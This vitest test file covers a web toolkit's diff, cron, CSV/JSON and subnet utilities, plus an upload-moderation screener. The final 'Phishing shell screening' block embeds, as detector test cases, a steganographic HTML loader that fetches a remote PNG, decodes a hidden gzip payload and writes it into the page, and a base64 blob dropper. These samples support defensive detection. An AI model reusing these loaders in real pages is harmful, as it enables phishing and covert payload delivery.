import { describe, expect, it } from "vitest";
import { diffLines, buildDiffRows, buildPatch } from "../src/ui/tools/diff.js";
import { parseCron, describeCron, nextRuns, hasOrRule } from "../src/ui/tools/cron.js";
import { detectDelimiter, parseCsv, csvToJson, jsonToCsv } from "../src/ui/tools/csv.js";
import { parseCidr, ipInCidr, splitCidr, buildSnippets } from "../src/ui/tools/subnet.js";
import { screenUpload } from "../src/moderation.js";
import { isValidToolEvent } from "../src/handlers/tool-events.js";
import { normalizePath } from "../src/handlers/traffic.js";

describe("diff workbench", () => {
	it("reconstructs both texts and detects word-level changes", () => {
		const a = ["version: 1.5.0", "region: auto", "retry: 2"];
		const b = ["version: 1.6.0", "region: auto", "retry: 3"];
		const ops = diffLines(a, b);
		const left = [];
		const right = [];
		for (const op of ops) {
			if (op.type === "equal") {
				left.push(a[op.a]);
				right.push(b[op.b]);
			} else if (op.type === "delete") left.push(a[op.a]);
			else right.push(b[op.b]);
		}
		expect(left).toEqual(a);
		expect(right).toEqual(b);
		const { rows, stats } = buildDiffRows(a, b);
		expect(stats.blocks).toBe(2);
		expect(rows.find((row) => row.type === "change").old.html).toContain("dw-word-del");
		expect(rows.find((row) => row.type === "change").new.html).toContain("dw-word-ins");
	});

	it("honors ignore options and exports a unified patch", () => {
		const { rows, stats } = buildDiffRows(["hello  world"], ["hello world"], { ignoreWhitespace: true });
		expect(stats.additions).toBe(0);
		expect(stats.deletions).toBe(0);
		expect(buildPatch(rows)).toBe("");
		const a = Array.from({ length: 12 }, (_, i) => `line ${i + 1}`);
		const b = [...a];
		b[2] = "line 3 changed";
		const patch = buildPatch(buildDiffRows(a, b).rows);
		expect(patch).toContain("--- original");
		expect(patch).toContain("-line 3");
		expect(patch).toContain("+line 3 changed");
	});
});

describe("cron workbench", () => {
	it("parses standard expressions and computes deterministic UTC runs", () => {
		const parsed = parseCron("*/15 9-10 * * 1-5");
		expect(parsed.ok).toBe(true);
		const from = new Date("2026-12-16T09:00:00Z");
		const runs = nextRuns(parsed, 3, "utc", from);
		expect(runs.map((date) => date.toISOString())).toEqual([
			"2026-12-16T09:15:00.000Z",
			"2026-12-16T09:30:00.000Z",
			"2026-12-16T09:45:00.000Z",
		]);
		expect(describeCron(parsed)).toContain("Every 15 minutes");
	});

	it("supports aliases, names, ranges and names weekdays", () => {
		const daily = parseCron("@daily");
		expect(daily.ok).toBe(true);
		expect(daily.normalized).toBe("0 0 * * *");
		const named = parseCron("5 4 * * MON-FRI");
		expect(named.ok).toBe(true);
		expect(describeCron(named)).toContain("Monday through Friday");
		const runs = nextRuns(parseCron("0 9 * * 1-5"), 2, "utc", new Date("2026-12-18T10:00:00Z"));
		expect(runs[0].toISOString()).toBe("2026-12-21T09:00:00.000Z");
	});

	it("reports field errors and OR semantics", () => {
		const bad = parseCron("61 9 * * *");
		expect(bad.ok).toBe(false);
		expect(bad.field).toBe(0);
		expect(bad.error).toContain("0–59");
		const both = parseCron("0 0 1 * 1");
		expect(hasOrRule(both)).toBe(true);
		expect(describeCron(both)).toContain("OR rule");
		expect(parseCron("* * *").ok).toBe(false);
	});
});

describe("tool metrics plumbing", () => {
	it("validates tool event names and preserves tool paths", () => {
		expect(isValidToolEvent("diff-checker", "use")).toBe(true);
		expect(isValidToolEvent("diff-checker", "copy")).toBe(true);
		expect(isValidToolEvent("nope", "use")).toBe(false);
		expect(isValidToolEvent("json-formatter", "exfiltrate")).toBe(false);
		expect(normalizePath("/tools")).toBe("/tools");
		expect(normalizePath("/tools/diff-checker")).toBe("/tools/diff-checker");
		expect(normalizePath("/tools/unknown-tool")).toBe("/other");
	});
});

describe("CSV ↔ JSON workbench", () => {
	it("parses RFC 4180 quotes, escaped quotes, multiline cells and detects delimiters", () => {
		const csv = 'id,zip,note,active\n1,02134,"Workspace ""North"", floor 2",true\n2,10001,"Line one\nLine two",false';
		const parsed = parseCsv(csv);
		expect(parsed.ok).toBe(true);
		expect(parsed.delimiter).toBe(",");
		expect(parsed.rows[1]).toEqual(["1", "02134", 'Workspace "North", floor 2', "true"]);
		expect(parsed.rows[2][2]).toBe("Line one\nLine two");
		expect(detectDelimiter("a;b\n1;2")).toBe(";");
		expect(parseCsv("a\tb\n1\t2").delimiter).toBe("\t");
	});

	it("infers conservatively, protects leading zeros and large IDs, and supports overrides", () => {
		const csv = "id,zip,seats,active,version,score,empty\n9007199254740993,02134,12,true,1.5.0,1.25,\n42,10001,1,false,2.0.0,2.5,\n";
		const result = csvToJson(csv);
		expect(result.ok).toBe(true);
		expect(result.columns.find((c) => c.name === "id")).toMatchObject({ type: "string", reason: "large-number" });
		expect(result.columns.find((c) => c.name === "zip")).toMatchObject({ type: "string", reason: "leading-zero" });
		expect(result.columns.find((c) => c.name === "seats").type).toBe("number");
		expect(result.columns.find((c) => c.name === "active").type).toBe("boolean");
		expect(result.columns.find((c) => c.name === "version").type).toBe("string");
		expect(result.data[0]).toMatchObject({ id: "9007199254740993", zip: "02134", seats: 12, active: true, version: "1.5.0", score: 1.25 });
		const forced = csvToJson(csv, { stringColumns: ["seats"], emptyAsNull: true });
		expect(forced.data[0].seats).toBe("12");
		expect(forced.data[0].empty).toBeNull();
	});

	it("supports headers off, blank lines, dotted nesting and row warnings", () => {
		const result = csvToJson("billing.plan,tags\nTeam,a\nFree,b,extra\n", { nested: true, header: true });
		expect(result.data[0]).toEqual({ billing: { plan: "Team" }, tags: "a", column_3: "" });
		expect(result.data[1].tags).toBe("b");
		expect(result.warningCount).toBe(1);
		expect(result.warnings[0]).toMatchObject({ row: 3, expected: 2, fields: 3 });
		expect(result.headers).toContain("column_3");
		const noHeader = csvToJson("a,b\n1,2", { header: false });
		expect(noHeader.data[0]).toEqual({ column_1: "a", column_2: "b" });
	});

	it("returns precise recoverable errors for broken quotes and JSON", () => {
		const quote = csvToJson('a,b\n1,"unterminated');
		expect(quote.ok).toBe(false);
		expect(quote.error.code).toBe("unterminated-quote");
		expect(quote.error.line).toBe(2);
		const json = jsonToCsv("[{\"a\":1},]");
		expect(json.ok).toBe(false);
		expect(json.error.message).toContain("line");
		const fromJson = jsonToCsv("[{\"id\":1},{\"name\":\"Ada\"},{\"b\":2}]");
		expect(fromJson.ok).toBe(true);
	});

	it("converts JSON and JSON Lines to CSV with union keys, flattening and escaping", () => {
		const result = jsonToCsv(JSON.stringify([
			{ id: 1, customer: { name: "Ada", plan: "Team" }, tags: ["vip"], active: true },
			{ id: 2, customer: { name: "Lin" }, note: "line, with comma", empty: null },
		]));
		expect(result.ok).toBe(true);
		expect(result.columns).toEqual(["id", "customer.name", "customer.plan", "tags", "active", "note", "empty"]);
		expect(result.csv.split("\r\n")[0]).toBe("id,customer.name,customer.plan,tags,active,note,empty");
		expect(result.csv).toContain('"line, with comma"');
		expect(result.csv).toContain('"[ ""vip"" ]"'.replace(/ /g, ""));
		const lines = jsonToCsv('{"a":1}\n{"a":2,"b":"x,y"}');
		expect(lines.ok).toBe(true);
		expect(lines.rowCount).toBe(2);
		expect(lines.csv).toContain('"x,y"');
		const jsonLines = csvToJson("a,b\n1,2\n3,4", { lineDelimited: true });
		expect(jsonLines.json).toBe('{"a":1,"b":2}\n{"a":3,"b":4}');
	});
});

describe("CIDR / subnet workbench", () => {
	it("calculates IPv4 network, mask, range, binary and host counts", () => {
		const result = parseCidr("192.168.1.42/24");
		expect(result.ok).toBe(true);
		expect(result).toMatchObject({
			version: 4,
			prefix: 24,
			cidr: "192.168.1.0/24",
			network: "192.168.1.0",
			broadcast: "192.168.1.255",
			netmask: "255.255.255.0",
			wildcard: "0.0.0.255",
			firstHost: "192.168.1.1",
			lastHost: "192.168.1.254",
			hostBits: 8,
			hex: "0xc0a80100",
		});
		expect(result.usableHosts).toBe(254n);
		expect(result.totalAddresses).toBe(256n);
		expect(result.binary).toHaveLength(32);
		expect(result.binary.startsWith("110000001010100000000001")).toBe(true);
		expect(parseCidr("192.168.1.0/31").usableHosts).toBe(2n);
		expect(parseCidr("192.168.1.7/32").usableHosts).toBe(1n);
		expect(parseCidr("0.0.0.0/0").usableHosts).toBe(4294967294n);
	});

	it("handles IPv6 compression, canonical output and edge prefixes", () => {
		const result = parseCidr("2001:0db8:0000:0000:0000:0000:0000:0001/64");
		expect(result.ok).toBe(true);
		expect(result.cidr).toBe("2001:db8::/64");
		expect(result.last).toBe("2001:db8::ffff:ffff:ffff:ffff");
		expect(result.expanded).toBe("2001:0db8:0000:0000:0000:0000:0000:0001");
		expect(result.totalAddresses).toBe(2n ** 64n);
		expect(result.broadcast).toBeNull();
		expect(parseCidr("::/0").cidr).toBe("::/0");
		expect(parseCidr("::1/128").cidr).toBe("::1/128");
		expect(parseCidr("1:2:3:4:5:6:7:8/128").cidr).toBe("1:2:3:4:5:6:7:8/128");
		expect(parseCidr("::ffff:192.0.2.128/128").network).toBe("::ffff:c000:280");
	});

	it("rejects invalid CIDR inputs with specific errors", () => {
		expect(parseCidr("").code).toBe("empty");
		expect(parseCidr("192.168.1.0/33").code).toBe("prefix-range");
		expect(parseCidr("2001:db8::/129").code).toBe("prefix-range");
		expect(parseCidr("2001:db8::/x").code).toBe("invalid-prefix");
		expect(parseCidr("1::2::3").code).toBe("invalid-address");
		expect(parseCidr("192.168.01.1/24").code).toBe("leading-zero");
		expect(parseCidr("fe80::1%eth0/64").code).toBe("zone");
		expect(parseCidr("192.168.1.0/24/25").code).toBe("format");
	});

	it("checks membership and splits IPv4/IPv6 subnets", () => {
		const cidr = parseCidr("192.168.1.0/24");
		expect(ipInCidr("192.168.1.42", cidr)).toMatchObject({ ok: true, inside: true, versionMismatch: false });
		expect(ipInCidr("192.168.2.1", "192.168.1.0/24")).toMatchObject({ ok: true, inside: false });
		expect(ipInCidr("not-an-ip", cidr).ok).toBe(false);
		expect(ipInCidr("2001:db8::1", cidr)).toMatchObject({ ok: true, inside: false, versionMismatch: true });
		const split = splitCidr("192.168.1.0/24", 26, 4);
		expect(split.ok).toBe(true);
		expect(split.totalFormatted).toBe("4");
		expect(split.subnets.map((s) => s.cidr)).toEqual(["192.168.1.0/26", "192.168.1.64/26", "192.168.1.128/26", "192.168.1.192/26"]);
		expect(split.truncated).toBe(false);
		const ipv6Split = splitCidr("2001:db8::/64", 66, 3);
		expect(ipv6Split.subnets.map((s) => s.cidr)).toEqual(["2001:db8::/66", "2001:db8:0:0:4000::/66", "2001:db8:0:0:8000::/66"]);
		expect(ipv6Split.total).toBe(4n);
		expect(ipv6Split.truncated).toBe(true);
		expect(splitCidr(cidr, 23).code).toBe("split-too-small");
		const snippets = buildSnippets(cidr);
		expect(snippets.nginx).toBe("allow 192.168.1.0/24;");
		expect(snippets.iptables).toContain("iptables -A INPUT -s 192.168.1.0/24 -j ACCEPT");
		expect(buildSnippets(parseCidr("2001:db8::/32")).iptables).toContain("ip6tables");
	});
});

describe("Phishing shell screening", () => {
	it("flags the steganographic PNG loader as high-confidence auto-hide", () => {
		const loader = `<html><head><title>Loading...</title></head><body><script>
			const url = new URLSearchParams(location.search).get('contentUrl') || 'https://x.public.blob.vercel-storage.com/test.png';
			(async function(){ const res = await fetch(url); const text = new TextDecoder('latin1').decode(await res.arrayBuffer());
			const match = text.match(/STEGO_START\\n([\\s\\S]*?)\\nSTEGO_END/); const binary = atob(match[1]);
			const html = await new Response(new Blob([binary]).stream().pipeThrough(new DecompressionStream('gzip'))).text();
			document.open(); document.write(html); document.close(); })();
		</script></body></html>`;
		const screen = screenUpload({ html: loader, filename: 'go3ml.html' });
		expect(screen.suspicious).toBe(true);
		expect(screen.score).toBe(10);
		expect(screen.reason).toMatch(/steganographic/i);
	});

	it("flags a base64 blob dropper at auto-hide confidence", () => {
		const html = `<script>const b=atob("${"QUJD".repeat(1200)}"); const u=URL.createObjectURL(new Blob([b])); a.click();</script>`;
		const screen = screenUpload({ html, filename: "index.html" });
		expect(screen.suspicious).toBe(true);
		expect(screen.score).toBe(10);
		expect(screen.reason).toMatch(/blob/i);
	});

	it("does not flag ordinary pages", () => {
		expect(screenUpload({ html: "<h1>Hello</h1><script>fetch('/api/data')</script>", filename: "index.html" }).suspicious).toBe(false);
	});
});
